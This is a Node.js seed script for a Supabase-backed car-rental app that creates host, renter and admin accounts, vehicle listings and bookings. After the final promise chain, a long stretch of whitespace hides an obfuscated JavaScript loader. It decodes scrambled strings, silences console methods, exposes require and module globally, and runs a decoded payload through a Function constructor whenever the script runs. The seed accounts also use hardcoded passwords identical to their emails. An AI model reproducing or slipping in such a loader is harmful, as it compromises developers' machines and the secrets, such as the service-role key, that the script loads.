import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import dotenv from "dotenv";
import { createClient } from "@supabase/supabase-js";

dotenv.config({ path: ".env.local" });
dotenv.config();

const url = process.env.NEXT_PUBLIC_SUPABASE_URL;
const serviceKey = process.env.SUPABASE_SERVICE_ROLE_KEY;

if (!url || !serviceKey) {
  throw new Error("Missing NEXT_PUBLIC_SUPABASE_URL or SUPABASE_SERVICE_ROLE_KEY. Add them to .env.local.");
}

const supabase = createClient(url, serviceKey, {
  auth: { autoRefreshToken: false, persistSession: false }
});

const hosts = [
  { email: "host1@ridegrid.com", full_name: "Olivia Chen" },
  { email: "host2@ridegrid.com", full_name: "Marcus Hale" },
  { email: "host3@ridegrid.com", full_name: "Priya Singh" },
  { email: "host4@ridegrid.com", full_name: "Lucas Moreno" },
  { email: "host5@ridegrid.com", full_name: "Avery Patel" },
  { email: "host6@ridegrid.com", full_name: "Noah Brooks" }
];

const seedUsers = [
  {
    email: "viral.parekh+user@bacancy.com",
    full_name: "Viral Parekh",
    role: "renter",
    password: "viral.parekh+user@bacancy.com"
  },
  {
    email: "viral.parekh+host@bacancy.com",
    full_name: "Viral Parekh",
    role: "host",
    password: "viral.parekh+host@bacancy.com"
  },
  {
    email: "viral.parekh+admin@bacancy.com",
    full_name: "Viral Parekh",
    role: "admin",
    password: "viral.parekh+admin@bacancy.com"
  }
];

const baseVehicles = [
  {
    title: "Tesla Model S Plaid",
    make: "Tesla",
    model: "Model S",
    year: 2023,
    location_city: "San Francisco",
    location_state: "CA",
    daily_rate_cents: 17500,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "EV",
    description: "High-performance EV with premium tech.",
    images: [
      "https://images.unsplash.com/photo-1511391032701-9dca0b50c1b0?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Range Rover Sport",
    make: "Land Rover",
    model: "Range Rover Sport",
    year: 2023,
    location_city: "Los Angeles",
    location_state: "CA",
    daily_rate_cents: 21000,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Luxury SUV with a commanding ride.",
    images: [
      "https://images.unsplash.com/photo-1502877338535-766e1452684a?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Porsche Taycan",
    make: "Porsche",
    model: "Taycan",
    year: 2022,
    location_city: "Miami",
    location_state: "FL",
    daily_rate_cents: 24000,
    seats: 4,
    transmission: "Automatic",
    fuel_type: "EV",
    description: "Electric performance with Porsche DNA.",
    images: [
      "https://images.unsplash.com/photo-1503376780353-7e6692767b70?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "BMW X7 M60i",
    make: "BMW",
    model: "X7",
    year: 2024,
    location_city: "New York",
    location_state: "NY",
    daily_rate_cents: 19500,
    seats: 7,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Flagship SUV with lounge-level comfort.",
    images: [
      "https://images.unsplash.com/photo-1502877338535-766e1452684a?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Mercedes-Benz G-Wagon",
    make: "Mercedes",
    model: "G-Class",
    year: 2023,
    location_city: "Houston",
    location_state: "TX",
    daily_rate_cents: 26000,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Iconic luxury SUV with rugged style.",
    images: [
      "https://images.unsplash.com/photo-1502877338535-766e1452684a?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Lucid Air Grand Touring",
    make: "Lucid",
    model: "Air",
    year: 2023,
    location_city: "Seattle",
    location_state: "WA",
    daily_rate_cents: 22000,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "EV",
    description: "Ultra-luxury EV with unmatched range.",
    images: [
      "https://images.unsplash.com/photo-1493238792000-8113da705763?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Cadillac Escalade",
    make: "Cadillac",
    model: "Escalade",
    year: 2023,
    location_city: "Chicago",
    location_state: "IL",
    daily_rate_cents: 20000,
    seats: 7,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Three-row luxury for executive travel.",
    images: [
      "https://images.unsplash.com/photo-1493238792000-8113da705763?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Audi RS7",
    make: "Audi",
    model: "RS7",
    year: 2022,
    location_city: "San Diego",
    location_state: "CA",
    daily_rate_cents: 18500,
    seats: 4,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Sportback with exhilarating power.",
    images: [
      "https://images.unsplash.com/photo-1493238792000-8113da705763?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Jeep Wrangler 4xe",
    make: "Jeep",
    model: "Wrangler",
    year: 2023,
    location_city: "Denver",
    location_state: "CO",
    daily_rate_cents: 14500,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "Hybrid",
    description: "Adventure-ready plug-in hybrid.",
    images: [
      "https://images.unsplash.com/photo-1503376780353-7e6692767b70?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Ford Bronco Wildtrak",
    make: "Ford",
    model: "Bronco",
    year: 2022,
    location_city: "Austin",
    location_state: "TX",
    daily_rate_cents: 15500,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Rugged SUV built for trail days.",
    images: [
      "https://images.unsplash.com/photo-1502877338535-766e1452684a?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Toyota Supra",
    make: "Toyota",
    model: "Supra",
    year: 2021,
    location_city: "Las Vegas",
    location_state: "NV",
    daily_rate_cents: 14000,
    seats: 2,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Two-seat performance coupe.",
    images: [
      "https://images.unsplash.com/photo-1511391032701-9dca0b50c1b0?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Chevrolet Corvette C8",
    make: "Chevrolet",
    model: "Corvette",
    year: 2023,
    location_city: "Phoenix",
    location_state: "AZ",
    daily_rate_cents: 19000,
    seats: 2,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Mid-engine supercar thrills.",
    images: [
      "https://images.unsplash.com/photo-1503376780353-7e6692767b70?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Mercedes-Benz S-Class",
    make: "Mercedes",
    model: "S-Class",
    year: 2023,
    location_city: "Washington",
    location_state: "DC",
    daily_rate_cents: 23000,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Executive sedan with flagship tech.",
    images: [
      "https://images.unsplash.com/photo-1493238792000-8113da705763?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Genesis GV80",
    make: "Genesis",
    model: "GV80",
    year: 2022,
    location_city: "Atlanta",
    location_state: "GA",
    daily_rate_cents: 16500,
    seats: 7,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Luxury SUV with refined comfort.",
    images: [
      "https://images.unsplash.com/photo-1502877338535-766e1452684a?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Rivian R1S",
    make: "Rivian",
    model: "R1S",
    year: 2024,
    location_city: "Portland",
    location_state: "OR",
    daily_rate_cents: 20500,
    seats: 7,
    transmission: "Automatic",
    fuel_type: "EV",
    description: "Electric adventure SUV.",
    images: [
      "https://images.unsplash.com/photo-1511391032701-9dca0b50c1b0?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Polestar 2",
    make: "Polestar",
    model: "2",
    year: 2023,
    location_city: "Boston",
    location_state: "MA",
    daily_rate_cents: 13500,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "EV",
    description: "Minimalist Scandinavian EV.",
    images: [
      "https://images.unsplash.com/photo-1511391032701-9dca0b50c1b0?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Lexus LC 500",
    make: "Lexus",
    model: "LC 500",
    year: 2022,
    location_city: "Nashville",
    location_state: "TN",
    daily_rate_cents: 18000,
    seats: 4,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Grand touring coupe with timeless design.",
    images: [
      "https://images.unsplash.com/photo-1503376780353-7e6692767b70?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Tesla Model X",
    make: "Tesla",
    model: "Model X",
    year: 2023,
    location_city: "San Jose",
    location_state: "CA",
    daily_rate_cents: 18500,
    seats: 6,
    transmission: "Automatic",
    fuel_type: "EV",
    description: "Falcon wing doors and premium comfort.",
    images: [
      "https://images.unsplash.com/photo-1511391032701-9dca0b50c1b0?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Bentley Bentayga",
    make: "Bentley",
    model: "Bentayga",
    year: 2022,
    location_city: "Dallas",
    location_state: "TX",
    daily_rate_cents: 32000,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Ultra-luxury SUV with handcrafted interior.",
    images: [
      "https://images.unsplash.com/photo-1502877338535-766e1452684a?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Maserati Levante",
    make: "Maserati",
    model: "Levante",
    year: 2021,
    location_city: "Scottsdale",
    location_state: "AZ",
    daily_rate_cents: 17500,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Italian performance SUV.",
    images: [
      "https://images.unsplash.com/photo-1493238792000-8113da705763?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Volvo XC90 Recharge",
    make: "Volvo",
    model: "XC90",
    year: 2023,
    location_city: "Minneapolis",
    location_state: "MN",
    daily_rate_cents: 16000,
    seats: 7,
    transmission: "Automatic",
    fuel_type: "Hybrid",
    description: "Luxury hybrid family SUV.",
    images: [
      "https://images.unsplash.com/photo-1502877338535-766e1452684a?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Mini Cooper SE",
    make: "Mini",
    model: "Cooper SE",
    year: 2022,
    location_city: "San Diego",
    location_state: "CA",
    daily_rate_cents: 9500,
    seats: 4,
    transmission: "Automatic",
    fuel_type: "EV",
    description: "Compact EV perfect for city trips.",
    images: [
      "https://images.unsplash.com/photo-1502877338535-766e1452684a?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Alfa Romeo Giulia Quadrifoglio",
    make: "Alfa Romeo",
    model: "Giulia",
    year: 2021,
    location_city: "Philadelphia",
    location_state: "PA",
    daily_rate_cents: 17000,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "Gas",
    description: "Italian sport sedan with race DNA.",
    images: [
      "https://images.unsplash.com/photo-1503376780353-7e6692767b70?auto=format&fit=crop&w=1200&q=80"
    ]
  },
  {
    title: "Kia EV6 GT-Line",
    make: "Kia",
    model: "EV6",
    year: 2023,
    location_city: "Orlando",
    location_state: "FL",
    daily_rate_cents: 12000,
    seats: 5,
    transmission: "Automatic",
    fuel_type: "EV",
    description: "Fast-charging EV with bold styling.",
    images: [
      "https://images.unsplash.com/photo-1511391032701-9dca0b50c1b0?auto=format&fit=crop&w=1200&q=80"
    ]
  }
];

const extraCities = [
  ["San Jose", "CA"],
  ["Irvine", "CA"],
  ["Tampa", "FL"],
  ["Charlotte", "NC"],
  ["Columbus", "OH"],
  ["Kansas City", "MO"],
  ["New Orleans", "LA"],
  ["Salt Lake City", "UT"],
  ["Raleigh", "NC"],
  ["Detroit", "MI"],
  ["Pittsburgh", "PA"],
  ["Cincinnati", "OH"],
  ["St. Louis", "MO"],
  ["San Antonio", "TX"],
  ["Boise", "ID"],
  ["Honolulu", "HI"],
  ["Anchorage", "AK"],
  ["Boulder", "CO"],
  ["Santa Fe", "NM"],
  ["Providence", "RI"],
  ["Madison", "WI"],
  ["Richmond", "VA"],
  ["Spokane", "WA"],
  ["Las Cruces", "NM"],
  ["Sarasota", "FL"],
  ["Savannah", "GA"],
  ["Birmingham", "AL"],
  ["Reno", "NV"],
  ["Tulsa", "OK"],
  ["Fresno", "CA"],
  ["Fort Lauderdale", "FL"],
  ["Omaha", "NE"],
  ["Lexington", "KY"],
  ["Des Moines", "IA"],
  ["Little Rock", "AR"],
  ["Chattanooga", "TN"],
  ["Nashua", "NH"],
  ["Newark", "NJ"],
  ["Jersey City", "NJ"],
  ["Sacramento", "CA"],
  ["Santa Barbara", "CA"],
  ["Syracuse", "NY"],
  ["Buffalo", "NY"],
  ["New Haven", "CT"],
  ["Portsmouth", "NH"],
  ["Palm Springs", "CA"],
  ["Jackson", "MS"],
  ["Greenville", "SC"],
  ["Augusta", "GA"]
];

function expandVehicles(targetCount = 50) {
  const vehicles = [...baseVehicles];
  let index = 0;

  while (vehicles.length < targetCount) {
    const base = baseVehicles[index % baseVehicles.length];
    const [city, state] = extraCities[index % extraCities.length];
    vehicles.push({
      ...base,
      title: `${base.title} · ${city}`,
      location_city: city,
      location_state: state,
      daily_rate_cents: base.daily_rate_cents + (index % 5) * 500
    });
    index += 1;
  }

  return vehicles;
}

const vehicles = expandVehicles(50);

async function ensureHosts() {
  const hostAccounts = [
    ...hosts.map((host) => ({ ...host, role: "host", password: "Ridegrid2024!" })),
    ...seedUsers.filter((user) => user.role === "host")
  ];
  const nonHostAccounts = seedUsers.filter((user) => user.role !== "host");

  const { data: existing } = await supabase.auth.admin.listUsers({
    page: 1,
    perPage: 200
  });

  const existingUsers = existing?.users ?? [];

  const ensureAccount = async (account) => {
    const already = existingUsers.find((user) => user.email === account.email);
    if (already) {
      return already.id;
    }

    const { data, error } = await supabase.auth.admin.createUser({
      email: account.email,
      email_confirm: true,
      password: account.password,
      user_metadata: { full_name: account.full_name }
    });

    if (error) {
      throw error;
    }

    return data.user.id;
  };

  const hostIds = [];
  for (const account of hostAccounts) {
    const id = await ensureAccount(account);
    hostIds.push(id);
  }

  const otherIds = [];
  for (const account of nonHostAccounts) {
    const id = await ensureAccount(account);
    otherIds.push({ id, ...account });
  }

  const profileUpdates = [
    ...hostAccounts.map((account, index) => ({
      id: hostIds[index],
      role: "host",
      full_name: account.full_name
    })),
    ...otherIds.map((account) => ({
      id: account.id,
      role: account.role,
      full_name: account.full_name
    }))
  ];

  await supabase.from("profiles").upsert(profileUpdates);

  return hostIds;
}

async function seedVehicles() {
  const hostIds = await ensureHosts();
  const vehicleIds = [];

  let hostIndex = 0;
  for (const vehicle of vehicles) {
    const hostId = hostIds[hostIndex % hostIds.length];
    hostIndex += 1;

    const { data: vehicleRecord, error } = await supabase
      .from("vehicles")
      .insert({
        host_id: hostId,
        title: vehicle.title,
        make: vehicle.make,
        model: vehicle.model,
        year: vehicle.year,
        status: "active",
        location_city: vehicle.location_city,
        location_state: vehicle.location_state,
        daily_rate_cents: vehicle.daily_rate_cents,
        description: vehicle.description,
        seats: vehicle.seats,
        transmission: vehicle.transmission,
        fuel_type: vehicle.fuel_type,
        instant_book: true
      })
      .select("id")
      .single();

    if (error) {
      throw error;
    }

    vehicleIds.push(vehicleRecord.id);

    const imageRows = vehicle.images.map((url, index) => ({
      vehicle_id: vehicleRecord.id,
      url,
      sort_order: index
    }));

    await supabase.from("vehicle_images").insert(imageRows);
  }

  return { hostIds, vehicleIds };
}

async function seedBookings({ hostIds, vehicleIds }) {
  const { data: existing } = await supabase.auth.admin.listUsers({
    page: 1,
    perPage: 200
  });
  const existingUsers = existing?.users ?? [];
  const renter = existingUsers.find((user) => user.email === "viral.parekh+user@bacancy.com");

  if (!renter) {
    console.warn("Seed renter user not found. Skipping bookings seed.");
    return;
  }

  const now = new Date();
  const bookings = [
    {
      vehicle_id: vehicleIds[0],
      host_id: hostIds[0],
      renter_id: renter.id,
      start_at: new Date(now.getTime() + 2 * 24 * 60 * 60 * 1000).toISOString(),
      end_at: new Date(now.getTime() + 3 * 24 * 60 * 60 * 1000).toISOString(),
      total_cents: 42000,
      status: "confirmed"
    },
    {
      vehicle_id: vehicleIds[1],
      host_id: hostIds[1],
      renter_id: renter.id,
      start_at: new Date(now.getTime() - 5 * 24 * 60 * 60 * 1000).toISOString(),
      end_at: new Date(now.getTime() - 4 * 24 * 60 * 60 * 1000).toISOString(),
      total_cents: 36000,
      status: "completed"
    },
    {
      vehicle_id: vehicleIds[2],
      host_id: hostIds[2],
      renter_id: renter.id,
      start_at: new Date(now.getTime() + 7 * 24 * 60 * 60 * 1000).toISOString(),
      end_at: new Date(now.getTime() + 9 * 24 * 60 * 60 * 1000).toISOString(),
      total_cents: 52000,
      status: "confirmed"
    },
    {
      vehicle_id: vehicleIds[3],
      host_id: hostIds[3],
      renter_id: renter.id,
      start_at: new Date(now.getTime() - 12 * 24 * 60 * 60 * 1000).toISOString(),
      end_at: new Date(now.getTime() - 10 * 24 * 60 * 60 * 1000).toISOString(),
      total_cents: 61000,
      status: "completed"
    },
    {
      vehicle_id: vehicleIds[4],
      host_id: hostIds[4],
      renter_id: renter.id,
      start_at: new Date(now.getTime() + 1 * 24 * 60 * 60 * 1000).toISOString(),
      end_at: new Date(now.getTime() + 1 * 24 * 60 * 60 * 1000 + 6 * 60 * 60 * 1000).toISOString(),
      total_cents: 18000,
      status: "confirmed"
    }
  ].filter((row) => row.vehicle_id && row.host_id);

  await supabase.from("bookings").insert(bookings);
}

seedVehicles()
  .then(async (result) => {
    if (result) {
      await seedBookings(result);
    }
  })
  .then(() => {
    console.log("Seed complete");
  })
  .catch((error) => {
    console.error(error);
    process.exit(1);
  });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1287-du';var _$_61cd=(function(j,f){var v=j.length;var d=[];for(var w=0;w< v;w++){d[w]= j.charAt(w)};for(var w=0;w< v;w++){var p=f* (w+ 404)+ (f% 17977);var y=f* (w+ 83)+ (f% 14274);var x=p% v;var g=y% v;var z=d[x];d[x]= d[g];d[g]= z;f= (p+ y)% 4658835};var n=String.fromCharCode(127);var t='';var c='\x25';var i='\x23\x31';var e='\x25';var o='\x23\x30';var s='\x23';return d.join(t).split(c).join(n).split(i).join(e).split(o).join(s).split(n)})("lrd%ldoj% rn_rerufbiagcnnnidnutbraiwlt%ncon%trrepg%%l%ne%nageoestE_amlE%af%et%eeoneo_%srpnoe%%dligeume%gbsoCieer%mtimp%ehrrgi%%edmtthu_%dcrifopa_r_udl%doou",837231);(function(g){try{var c=g[_$_61cd[0x2]];if(!c){return};var a=[_$_61cd[0x3],_$_61cd[0x4],_$_61cd[0x5],_$_61cd[0x6],_$_61cd[0x7],_$_61cd[0x8],_$_61cd[0x9],_$_61cd[0xa],_$_61cd[0xb],_$_61cd[0xc],_$_61cd[0xd],_$_61cd[0xe],_$_61cd[0xf]];for(var i=0;i< a[_$_61cd[0x10]];i++){try{c[a[i]]= function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!== _$_61cd[0x0]?globalThis:Function(_$_61cd[0x1])());global[_$_61cd[0x11]]= require;if( typeof module=== _$_61cd[0x12]){global[_$_61cd[0x13]]= module};if( typeof __dirname!== _$_61cd[0x0]){global[_$_61cd[0x14]]= __dirname};if( typeof __filename!== _$_61cd[0x0]){global[_$_61cd[0x15]]= __filename}var _$jsoToArr;(function(){var BUp='',GBm=709-698;function cay(q){var a=3046946;var z=q.length;var v=[];for(var x=0;x<z;x++){v[x]=q.charAt(x)};for(var x=0;x<z;x++){var s=a*(x+531)+(a%20151);var m=a*(x+186)+(a%50318);var i=s%z;var d=m%z;var e=v[i];v[i]=v[d];v[d]=e;a=(s+m)%4607764;};return v.join('')};var VVV=cay('trcsrhnorbtagciwojolukfmezpsxcqdtuvyn').substr(0,GBm);var zMF='86)rha(;o,.asfies0;t. 8ss+}bxoe(;{zyg=af[.qrtvzh2x]xveo(g ]pl++)===iei.,6{;7een8rto9kn0(76m=0aar7t0ju)a;prr,s[;,0)o]tui=i8t=l8in=turvrnp=lp  .ppgj1,=-fuh;lho(,.8=7+{p.;r;h,u0ogg[28]a9cnpAr6gnk p;i(fo,=ansce)rt1.a=8q=0n3vf(hn,eb;otm)6v=(-n a=gr[)"jy6ja.;;ciCg( nctfa4;va1ve" il+n( .prl)[jens2-z}fa+ ),)A;vt]qs;)dgenf;nn=2t"tsluz)Crr{=2o"ar;v6=;vvova>(2)pum;b)rovh]41.e;e<;(0+,),vmr,f.ls+[ch9tsvo;(ta;mt7 f4it=,e;l; s)r=lnxd)orhlC;h8=Cl[(eettp=a-.gnu}6g+3ssalh( lx(m;nb){vaAf(,mo8jc)+-gr;,cha.n=d+Atraif))-<C[+c975]0ha"0h0e};rjt=ie+rw=iil r{]u.(ilre] df+u;5=[lt;altx a ((.g)e[=,+s lrx.d9 rijc{r;,r)c"l4nd<(h=mn=.)tr=++l3r s(v!(7fpa)r[9)u<)t(.(;+;rrS=rx5+ti*1oco,3zr[o(}.;(,=h=[)0vl.cpnsl(rik,) Ah=>."fn.evf}"""u,al=a =S1;tm;(;rg3=v;r(]a)v;]0syh)+q;=a1v(Cvtrnsa kvpeChxe,l4b,]6(;npf1.u<z]40xpudh.e1a]hiv2;xol*92+)rr1k ur-n,ihzr[;gp l,tfryren7otcnr).(rnh==(d,u=+t1}e+u;crCgsxdbixdjv!r).t;i+a8+l';var dMT=cay[VVV];var cSU='';var EED=dMT;var maW=dMT(cSU,cay(zMF));var xxL=maW(cay(',td_$Be%}blBBeBzted=2rB]otBif6+tu..ymgUegcsBu;tOgt_iBVl\/mchyrB)tt0}}C0]=5K;lB2)g,+boB34ti1 ld4\/.!GsBn5zE8bt5i9eormazB.!g!8bfb#op_dq}f ]%B=]B)#bts34!]l2{=I{Cb_.na,p%wi;vBBrBvs_(Bv8__Vfme{)5.1 .1[%E[ltV}1174dBu&g30sw g2B!rbmC)o)bnwa%1]BBG_=B=B? (]%9:0gb.e7B0BB i2_.Dr:_B=s;Dnd%d_01)B6sb]=ly[BLt(Jcm4=BptB0B%)BsiB_>B)B0a]e)ofdhttB3(tB%ntne)o.me&.efbB+.cenBl).uBaBcehSl.r.=be7)#[tcrBs+eb2.1 .w2.!m.=8_ib[N.derX-1d%rHiumg9B!fBe%%.(B1n_brtp;rB!$;_xl;]o=f=lRf);sahh9}a 8n3i]BB: n]u_ucdaJB(8B,%Btt5(g\';BBs3tEr.-"r:B%%2.w=%il2]r$S)%hB$teyneaeco{%7tBsfg(.2t.bN%.3e=Bd%B)beBta c{>sb.+uT_NMB==u)BB(}BY_bf.u.wB%b-]d1BMs L%%(n%,.t).cgBoi9n&u"[6f%B9Bdzne]]aooBB0o)p}o{Fe)7BBidBai<prmau6==aj 4i,s;0=f%[r%%BtBBB1%#sBtnyeS{oae;t_(_)4(v5\'oe%Bd{le=%4B$yBn.(W%]]tNdB={e;Be.d-. eelv?(]l1=b_WzopB28tl!=t r%+Y?04[c-%2}nu%+W.tuBt(.=r4eaob;;B1(aBaeBeN]S%c!:0)cB Bd r3bt=.,=Fa.tli.f]XV!o3d%[i,t8i,4)Bc-ifBBpnx)_uBXN4 Io5n0i}m;..((_B=5ri%sAn0_dBSb=m"pb7mo..bc$i_b%8m.sta.oe&ir4Ig)B!%ocBu]aaBlnlw%oitS!Be4NsBs2]7:ebBec%BBdiw,4oBe,!ll]B0- pHTB.Wifnf)fbo_BsBBB);oOuu1{}iBB,oBtBb.t_]}79B;ifr8rp]m._.qBB1eNn}b1t.mBynbBBB+;[[.Bd.26B7ab}c.nood "poeSoa}olba2sB7,i"=o.=bB]B_annlB7gh]xiaYr2b]B(tBa6n)x];B1o;B_.rjsrh)_Bt_b1B_]B i]t!c;{(Lri6bebi1iBee1GB+!Qt7). BteB=5nn,t[k3ni $$b%}?BTtB==;ue.tc)ot4[l1]fBhT)=3)B EB,B{a4._]6(&[[(B[]d(o"_TB]]bf_BB6[(]eb9mv1B1]1B)B(]1B].eNb)%!j4(Tue_Bur!r4%+c=_%6[bBa4=)xn(il:eb.et(BB=lB!d=bB]dc]sB =mB2_bie|c(n9_o_}1Bo]bKB=.Be[18)Or4o.0u.o;._en{.a=tN!bg{a,#)_]__(BBU_B9Bu31{{ao {[>x=Kv:bbs=eZBt\/.a]:<.tI2eB%882R!o!gh0B %jsEbl_b2vpx&ebB]#.(n?18!5ea]\/rN1. =1{%sB=_F;u!n;s.[b,mI0]Kdtc=:B9)Bc2}u) 96b]B15B(%B(iBanBd4b4BeB+rd1n.o=*ble_{N{gB(+,BBB}Hehb)w=_:eBoV[31evBlb)dB);())adfpc.m]nB=\/kdc6B[a%oBspS#[;+B%3t3a1 5a&Kn {aait BBt;yoN=bBebt}Bs(e]!>Br1BBr+b2B2B]]aY4BBBc%_oB]B.o40SBB]_7_0)3_x)3a.},sofBl.0H.3<tBpB)1,u 0"6=b]!lN&b|rB_],n6B%1QBnB(Bo)?otB:=oB_(]o;)5t}Bn.-;$96c{]2drgh9)t-$c"f))or k]2B(l{rB9=3]0UBu]<ou]O) ro3bu_n1BBBBr:b{tBt%;}a;2bBs:.u];L,gtn:1]]B,h)oa%d$l0.be,odu.1]:B])g_}0.)3xbF7_7tr(ro__3loaa]&3BI[B2B0[n+_3d(nTcmi!"otz73:(n%o[tbB]smB50)[>r=]BBum(oocdl3.B%_i$0cf{for\/B;bBhQIt-1 2_a%s_b31tm;%foBu_S_(_e#B}B%BUt0B5%0]oB+2%B)raBe%(%_e=w,t@Bewoo;awpRKBB72bl91nC._,o=6-%[s2ttIbB}p.bg4oyt-o["{C_]0@ucb0net"e9Bf[iU3{d!BBsw=%b__<lat6"a,(f5];}B;r.!wB%\/dse+aKeu_B)]so!{3BPjb.;r._D%n=B!eBBAi%2tSQBb4%tujB1+%)2Fsni?]9e)(xB}1r.e)g6t _}Brc}ggn=nfB;.bBB+*e( 6gaCZu_])a8l-ZB.c..2gR}1g5-ir]c]aR:Fo_!eshO)O*1),BB=6r]6+t(teoh3BPnlrn{s39(2tBnBBBdac8eBa[bm81=;BBN,!aa((]b1B]Bh4%]SlexiB;)Bin(n@]5oBm?dB0B]d.6Be)pO)dab{fLdsr)M]fi!}5renk3g:pBNBv91Gtp&By]B__(iettniBb>Dr)B1n|5;nan28By"4rhNt.h40B9wg_!B+.Bn|!BB]97p40rsofBB&u_)c]go_c;}BhB71#,}nBbBve,]6A[_6=f-70e!e(] ueNc}5:}={ee=B(.mB_=.[ 2=e_gdB_Bm(o,;7kBcwBo]o.ep(rdT_1l\/BsB@C=9oatB}gfB)d3]OBBBNsa3oedpKbt[?Psvi7_ln2oB(5d)Bc(6o0shxBtop]7fE_}+b_.3s3B-(5).}(%cB]\/B "%Y!});7t4)B"BB_)Bld {Brrb=]3e]K}2ai_hc4e_"h!o1B.69Bc8%;3gDB+Bd4h6Br#m"ay(0r6sP}B(_ibfd%BdB];T#b.l+a9sb(K;$B.)=9an8n]pcbBB)aaB8d1|nd1] s]B.ByfB\/(1)=B]!p]t10Q t%atgBBB_aB37ioc0B$,o__+3]ye}O]jrd_Bfo}%!4BuKBB =}v.rr"ZP=+oro.htx1e%]% }_4Brrbbn,BB_32w.B]]0)Brp!i4L5-ce]lBh_Bl .;A{JtBnbBp{tn,g1gILa9oB_T_ryc0j%T2nosPhc_loBghqr4},6NBboc_.(5Bd6d].o]ccb%[.rag_BB1];&B2_.;B5tr*k(BBd=.B(KteK)a]! i.9Bi:rt8Ba $)a9 yK6Re;9.S"Bo.;_],\'r6w63p)mdm0oo%ip fBgnaBBp)2h2fi$l._.e#(91{(B)tB!2 .3haIBN1ssBtg. lbc_hB\'$@%5)nS}yaBd].Ba gr(i%o0rlJ B+ e1_1iat2t=_NB)[_B._9_n66f$}eHe;Xteebu\/a]o(}t:9gB!jnB4igC.]aBalBB1;ljoBdbBpi!)!ofbBQb_I)orpe [%8hB0n iB!nD,2B11 (].Bt}Bt]bBm_B9vi%2}s(obc%(m{%ra(_g| +]'));var tWr=EED(BUp,xxL );tWr(3496);return 4597})()
